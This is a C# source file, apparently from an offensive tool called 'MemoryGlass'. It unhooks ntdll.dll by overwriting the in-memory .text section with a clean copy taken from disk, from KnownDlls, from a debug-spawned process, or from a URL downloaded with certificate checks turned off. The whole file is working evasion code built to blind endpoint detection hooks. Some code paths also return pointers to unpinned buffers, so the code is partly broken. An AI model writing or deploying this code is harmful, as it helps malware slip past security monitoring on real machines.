using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;


namespace MemoryGlass
{
    /// <summary>
    /// Provides functionality for unhooking and replacing ntdll.dll to bypass userland hooks.
    /// </summary>
    internal static class NtdllUnhookingService
    {
        #region Constants

        private const uint GENERIC_READ = 0x80000000;
        private const uint FILE_SHARE_READ = 0x00000001;
        private const uint OPEN_EXISTING = 3;
        private const uint FILE_ATTRIBUTE_NORMAL = 0x00000080;
        private const uint PAGE_READONLY = 0x02;
        private const uint SEC_IMAGE_NO_EXECUTE = 0x11000000;
        private const uint FILE_MAP_READ = 4;
        private const uint PAGE_EXECUTE_WRITECOPY = 0x80;
        private const uint OBJ_CASE_INSENSITIVE = 0x00000040;
        private const int SECTION_MAP_READ = 0x0004;
        private const uint DEBUG_PROCESS = 0x00000001;
        private const int OFFSET_MAPPED_DLL = 4096;
        private const int OFFSET_FROM_DISK_DLL = 0x400;
        private const int MAX_PATH = 260;

        // PE Header offsets
        private const int DOS_HEADER_E_LFANEW_OFFSET = 0x3C;
        private const int NT_HEADERS_OFFSET = 24;
        private const int OPTIONAL_HEADER_SIZEOF_CODE_OFFSET = 4;
        private const int OPTIONAL_HEADER_BASEOFCODE_OFFSET = 20;

        // PE Signatures
        private const ushort PE32_MAGIC = 0x10B;
        private const ushort PE32_PLUS_MAGIC = 0x20B;

        #endregion

        #region Kernel32 P/Invoke

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateFileA(
            string lpFileName,
            uint dwDesiredAccess,
            uint dwShareMode,
            uint lpSecurityAttributes,
            uint dwCreationDisposition,
            uint dwFlagsAndAttributes,
            uint hTemplateFile);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualProtect(
            IntPtr lpAddress,
            uint dwSize,
            uint flNewProtect,
            out uint lpflOldProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr handle);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateFileMappingA(
            IntPtr hFile,
            uint lpFileMappingAttributes,
            uint flProtect,
            uint dwMaximumSizeHigh,
            uint dwMaximumSizeLow,
            string lpName);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr MapViewOfFile(
            IntPtr hFileMappingObject,
            uint dwDesiredAccess,
            uint dwFileOffsetHigh,
            uint dwFileOffsetLow,
            uint dwNumberOfBytesToMap);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint ReadProcessMemory(
            IntPtr hProcess,
            IntPtr lpBaseAddress,
            [Out] byte[] lpBuffer,
            int dwSize,
            out uint lpNumberOfBytesRead);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool CreateProcess(
            string lpApplicationName,
            string lpCommandLine,
            IntPtr lpProcessAttributes,
            IntPtr lpThreadAttributes,
            bool bInheritHandles,
            uint dwCreationFlags,
            IntPtr lpEnvironment,
            string lpCurrentDirectory,
            ref STARTUPINFO lpStartupInfo,
            out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("kernel32.dll")]
        private static extern bool DebugActiveProcessStop(int dwProcessId);

        [DllImport("kernel32.dll")]
        private static extern bool TerminateProcess(IntPtr hProcess, uint uExitCode);

        [DllImport("psapi.dll", SetLastError = true)]
        private static extern bool EnumProcessModules(
            IntPtr hProcess,
            IntPtr[] lphModule,
            uint cb,
            out uint lpcbNeeded);

        [DllImport("psapi.dll", SetLastError = true)]
        private static extern uint GetModuleFileNameEx(
            IntPtr hProcess,
            IntPtr hModule,
            StringBuilder lpFilename,
            int nSize);

        #endregion

        #region Ntdll P/Invoke

        [DllImport("ntdll.dll", SetLastError = true)]
        private static extern uint NtOpenSection(
            ref IntPtr FileHandle,
            int DesiredAccess,
            ref OBJECT_ATTRIBUTES ObjectAttributes);

        #endregion

        #region Structures

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct UNICODE_STRING
        {
            public ushort Length;
            public ushort MaximumLength;
            [MarshalAs(UnmanagedType.LPWStr)]
            public string Buffer;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct OBJECT_ATTRIBUTES
        {
            public uint Length;
            public IntPtr RootDirectory;
            public IntPtr ObjectName;
            public uint Attributes;
            public IntPtr SecurityDescriptor;
            public IntPtr SecurityQualityOfService;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct STARTUPINFO
        {
            public int cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public int dwX;
            public int dwY;
            public int dwXSize;
            public int dwYSize;
            public int dwXCountChars;
            public int dwYCountChars;
            public int dwFillAttribute;
            public int dwFlags;
            public short wShowWindow;
            public short cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        #endregion

        #region Public Methods

        /// <summary>
        /// Replaces the local ntdll.dll with a clean copy from the specified source.
        /// </summary>
        /// <param name="option">Source option: "disk", "knowndlls", "debugproc", or "download"</param>
        /// <param name="wildcardField">Optional parameter specific to the chosen option</param>
        public static void ReplaceLibrary(string option, string wildcardField)
        {
            IntPtr unhookedNtdllTxt = IntPtr.Zero;
            IntPtr unhookedNtdllHandle;

            switch (option.ToLowerInvariant())
            {
                case "disk":
                    wildcardField = string.IsNullOrEmpty(wildcardField) 
                        ? @"C:\Windows\System32\ntdll.dll" 
                        : wildcardField;
                    unhookedNtdllHandle = MapNtdllFromDisk(wildcardField);
                    unhookedNtdllTxt = unhookedNtdllHandle + OFFSET_MAPPED_DLL;
                    break;

                case "knowndlls":
                    unhookedNtdllHandle = MapNtdllFromKnownDlls();
                    unhookedNtdllTxt = unhookedNtdllHandle + OFFSET_MAPPED_DLL;
                    break;

                case "debugproc":
                    wildcardField = string.IsNullOrEmpty(wildcardField) 
                        ? @"C:\Windows\System32\calc.exe" 
                        : wildcardField;
                    unhookedNtdllTxt = GetNtdllFromDebugProcess(wildcardField);
                    break;

                case "download":
                    wildcardField = string.IsNullOrEmpty(wildcardField) 
                        ? "http://127.0.0.1/ntdll.dll" 
                        : wildcardField;
                    unhookedNtdllHandle = GetNtdllFromUrl(wildcardField);
                    unhookedNtdllTxt = unhookedNtdllHandle + OFFSET_FROM_DISK_DLL;
                    break;

                default:
                    Console.WriteLine("[-] Invalid option. Use: disk, knowndlls, debugproc, or download");
                    return;
            }

            // Get local ntdll information
            IntPtr localNtdllHandle = GetLocalNtdllHandle();
            int[] textSectionInfo = GetTextSectionInfo(localNtdllHandle);
            int localNtdllTxtBase = textSectionInfo[0];
            int localNtdllTxtSize = textSectionInfo[1];
            IntPtr localNtdllTxt = localNtdllHandle + localNtdllTxtBase;

            // Replace the .text section
            Console.WriteLine($"[+] Copying {localNtdllTxtSize} bytes from 0x{unhookedNtdllTxt:X} to 0x{localNtdllTxt:X}");
            ReplaceNtdllTextSection(unhookedNtdllTxt, localNtdllTxt, localNtdllTxtSize);
        }

        #endregion

        #region Private Helper Methods

        /// <summary>
        /// Maps ntdll.dll from disk and returns the view address.
        /// </summary>
        private static IntPtr MapNtdllFromDisk(string ntdllPath)
        {
            IntPtr hFile = CreateFileA(ntdllPath, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
            if (hFile == IntPtr.Zero || hFile == new IntPtr(-1))
            {
                throw new InvalidOperationException($"Failed to open file: {ntdllPath}");
            }

            try
            {
                IntPtr hSection = CreateFileMappingA(hFile, 0, PAGE_READONLY | SEC_IMAGE_NO_EXECUTE, 0, 0, string.Empty);
                if (hSection == IntPtr.Zero)
                {
                    throw new InvalidOperationException("Failed to create file mapping");
                }

                try
                {
                    IntPtr pNtdllBuffer = MapViewOfFile(hSection, FILE_MAP_READ, 0, 0, 0);
                    if (pNtdllBuffer == IntPtr.Zero)
                    {
                        throw new InvalidOperationException("Failed to map view of file");
                    }

                    return pNtdllBuffer;
                }
                finally
                {
                    CloseHandle(hSection);
                }
            }
            finally
            {
                CloseHandle(hFile);
            }
        }

        /// <summary>
        /// Maps ntdll.dll from the KnownDlls folder and returns the view address.
        /// </summary>
        private static IntPtr MapNtdllFromKnownDlls()
        {
            string dllName = IntPtr.Size == 4 
                ? @"\KnownDlls32\ntdll.dll" 
                : @"\KnownDlls\ntdll.dll";

            OBJECT_ATTRIBUTES objectAttributes = InitializeObjectAttributes(dllName, OBJ_CASE_INSENSITIVE);

            IntPtr hSection = IntPtr.Zero;
            uint ntStatus = NtOpenSection(ref hSection, SECTION_MAP_READ, ref objectAttributes);
            if (ntStatus != 0)
            {
                throw new InvalidOperationException($"NtOpenSection failed with NTSTATUS: 0x{ntStatus:X}");
            }

            try
            {
                IntPtr pNtdllBuffer = MapViewOfFile(hSection, SECTION_MAP_READ, 0, 0, 0);
                if (pNtdllBuffer == IntPtr.Zero)
                {
                    throw new InvalidOperationException("Failed to map view of file from KnownDlls");
                }

                return pNtdllBuffer;
            }
            finally
            {
                CloseHandle(hSection);
            }
        }

        /// <summary>
        /// Creates a debug process, extracts its clean ntdll.dll .text section, and returns the buffer address.
        /// </summary>
        private static unsafe IntPtr GetNtdllFromDebugProcess(string processPath)
        {
            STARTUPINFO si = new STARTUPINFO { cb = Marshal.SizeOf(typeof(STARTUPINFO)) };
            
            if (!CreateProcess(processPath, null, IntPtr.Zero, IntPtr.Zero, false, DEBUG_PROCESS, IntPtr.Zero, null, ref si, out PROCESS_INFORMATION pi))
            {
                throw new InvalidOperationException($"Failed to create debug process: {processPath}");
            }

            try
            {
                IntPtr localNtdllHandle = GetLocalNtdllHandle();
                int[] textSectionInfo = GetTextSectionInfo(localNtdllHandle);
                int localNtdllTxtBase = textSectionInfo[0];
                int localNtdllTxtSize = textSectionInfo[1];
                IntPtr localNtdllTxt = localNtdllHandle + localNtdllTxtBase;

                byte[] ntdllBuffer = new byte[localNtdllTxtSize];
                uint bytesRead = ReadProcessMemory(pi.hProcess, localNtdllTxt, ntdllBuffer, ntdllBuffer.Length, out _);
                if (bytesRead == 0)
                {
                    throw new InvalidOperationException("Failed to read ntdll from debug process");
                }

                // Pin the buffer and return pointer
                fixed (byte* p = ntdllBuffer)
                {
                    return (IntPtr)p;
                }
            }
            finally
            {
                DebugActiveProcessStop(pi.dwProcessId);
                TerminateProcess(pi.hProcess, 0);
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
            }
        }

        /// <summary>
        /// Downloads ntdll.dll from a URL and returns the buffer address.
        /// WARNING: This method disables certificate validation.
        /// </summary>
        private static unsafe IntPtr GetNtdllFromUrl(string dllUrl)
        {
            Console.WriteLine($"[+] Downloading from URL: {dllUrl}");

            // WARNING: This disables certificate validation - use with caution
            System.Net.ServicePointManager.ServerCertificateValidationCallback = (sender, cert, chain, errors) => true;
            System.Net.ServicePointManager.SecurityProtocol = System.Net.SecurityProtocolType.Tls12;

            using (var webClient = new System.Net.WebClient())
            {
                try
                {
                    byte[] buffer = webClient.DownloadData(dllUrl);
                    fixed (byte* p = buffer)
                    {
                        return (IntPtr)p;
                    }
                }
                catch (Exception ex)
                {
                    throw new InvalidOperationException($"Failed to download ntdll from URL: {dllUrl}", ex);
                }
            }
        }

        /// <summary>
        /// Gets the handle to the locally loaded ntdll.dll module.
        /// </summary>
        private static IntPtr GetLocalNtdllHandle()
        {
            using (Process process = Process.GetCurrentProcess())
            {
                IntPtr processHandle = process.Handle;
                IntPtr[] moduleHandles = new IntPtr[1024];

                if (!EnumProcessModules(processHandle, moduleHandles, (uint)(IntPtr.Size * moduleHandles.Length), out uint bytesNeeded))
                {
                    throw new InvalidOperationException("Failed to enumerate process modules");
                }

                int moduleCount = (int)(bytesNeeded / IntPtr.Size);
                StringBuilder modulePath = new StringBuilder(MAX_PATH);

                for (int i = 0; i < moduleCount; i++)
                {
                    if (GetModuleFileNameEx(processHandle, moduleHandles[i], modulePath, modulePath.Capacity) > 0)
                    {
                        string fileName = System.IO.Path.GetFileName(modulePath.ToString());
                        if (fileName.Equals("ntdll.dll", StringComparison.OrdinalIgnoreCase))
                        {
                            return moduleHandles[i];
                        }
                    }
                }

                throw new InvalidOperationException("Could not find ntdll.dll in current process");
            }
        }

        /// <summary>
        /// Retrieves the .text section base offset and size from a PE image.
        /// </summary>
        /// <returns>Array containing [baseOfCode, sizeOfCode]</returns>
        private static int[] GetTextSectionInfo(IntPtr ntdllAddress)
        {
            IntPtr hProcess = Process.GetCurrentProcess().Handle;

            // Verify DOS header signature
            byte[] data = new byte[2];
            ReadProcessMemory(hProcess, ntdllAddress, data, data.Length, out _);
            string dosSignature = Encoding.Default.GetString(data);
            if (dosSignature != "MZ")
            {
                throw new InvalidOperationException("Invalid DOS header signature");
            }

            // Read e_lfanew offset
            data = new byte[4];
            IntPtr e_lfanew_addr = ntdllAddress + DOS_HEADER_E_LFANEW_OFFSET;
            ReadProcessMemory(hProcess, e_lfanew_addr, data, 4, out _);
            int e_lfanew = BitConverter.ToInt32(data, 0);

            // Verify PE signature
            IntPtr imageNtHeadersAddr = ntdllAddress + e_lfanew;
            data = new byte[2];
            ReadProcessMemory(hProcess, imageNtHeadersAddr, data, data.Length, out _);
            string peSignature = Encoding.Default.GetString(data);
            if (peSignature != "PE")
            {
                throw new InvalidOperationException("Invalid NT header signature");
            }

            // Verify Optional Header magic
            IntPtr optionalHeadersAddr = imageNtHeadersAddr + NT_HEADERS_OFFSET;
            data = new byte[4];
            ReadProcessMemory(hProcess, optionalHeadersAddr, data, data.Length, out _);
            ushort optionalHeaderMagic = BitConverter.ToUInt16(data, 0);
            if (optionalHeaderMagic != PE32_PLUS_MAGIC && optionalHeaderMagic != PE32_MAGIC)
            {
                throw new InvalidOperationException("Invalid Optional Header magic value");
            }

            // Read SizeOfCode
            IntPtr sizeOfCodeAddr = optionalHeadersAddr + OPTIONAL_HEADER_SIZEOF_CODE_OFFSET;
            data = new byte[4];
            ReadProcessMemory(hProcess, sizeOfCodeAddr, data, data.Length, out _);
            int sizeOfCode = BitConverter.ToInt32(data, 0);

            // Read BaseOfCode
            IntPtr baseOfCodeAddr = optionalHeadersAddr + OPTIONAL_HEADER_BASEOFCODE_OFFSET;
            data = new byte[4];
            ReadProcessMemory(hProcess, baseOfCodeAddr, data, data.Length, out _);
            int baseOfCode = BitConverter.ToInt32(data, 0);

            return new[] { baseOfCode, sizeOfCode };
        }

        /// <summary>
        /// Replaces the local ntdll .text section with a clean version.
        /// </summary>
        private static unsafe void ReplaceNtdllTextSection(IntPtr unhookedNtdllTxt, IntPtr localNtdllTxt, int localNtdllTxtSize)
        {
            // Change memory protection to writable
            if (!VirtualProtect(localNtdllTxt, (uint)localNtdllTxtSize, PAGE_EXECUTE_WRITECOPY, out uint oldProtection))
            {
                throw new InvalidOperationException("Failed to change memory protection to PAGE_EXECUTE_WRITECOPY");
            }

            // Copy clean ntdll .text section
            Buffer.MemoryCopy((void*)unhookedNtdllTxt, (void*)localNtdllTxt, localNtdllTxtSize, localNtdllTxtSize);

            // Restore original memory protection
            if (!VirtualProtect(localNtdllTxt, (uint)localNtdllTxtSize, oldProtection, out _))
            {
                throw new InvalidOperationException("Failed to restore original memory protection");
            }
        }

        /// <summary>
        /// Initializes an OBJECT_ATTRIBUTES structure for native API calls.
        /// </summary>
        private static OBJECT_ATTRIBUTES InitializeObjectAttributes(string objectName, uint attributes)
        {
            UNICODE_STRING unicodeString = new UNICODE_STRING
            {
                Buffer = objectName,
                Length = (ushort)(objectName.Length * 2),
                MaximumLength = (ushort)(objectName.Length * 2 + 2)
            };

            IntPtr objectNamePtr = Marshal.AllocHGlobal(Marshal.SizeOf(unicodeString));
            Marshal.StructureToPtr(unicodeString, objectNamePtr, false);

            return new OBJECT_ATTRIBUTES
            {
                Length = (uint)Marshal.SizeOf(typeof(OBJECT_ATTRIBUTES)),
                RootDirectory = IntPtr.Zero,
                ObjectName = objectNamePtr,
                Attributes = attributes,
                SecurityDescriptor = IntPtr.Zero,
                SecurityQualityOfService = IntPtr.Zero
            };
        }

        #endregion
    }
}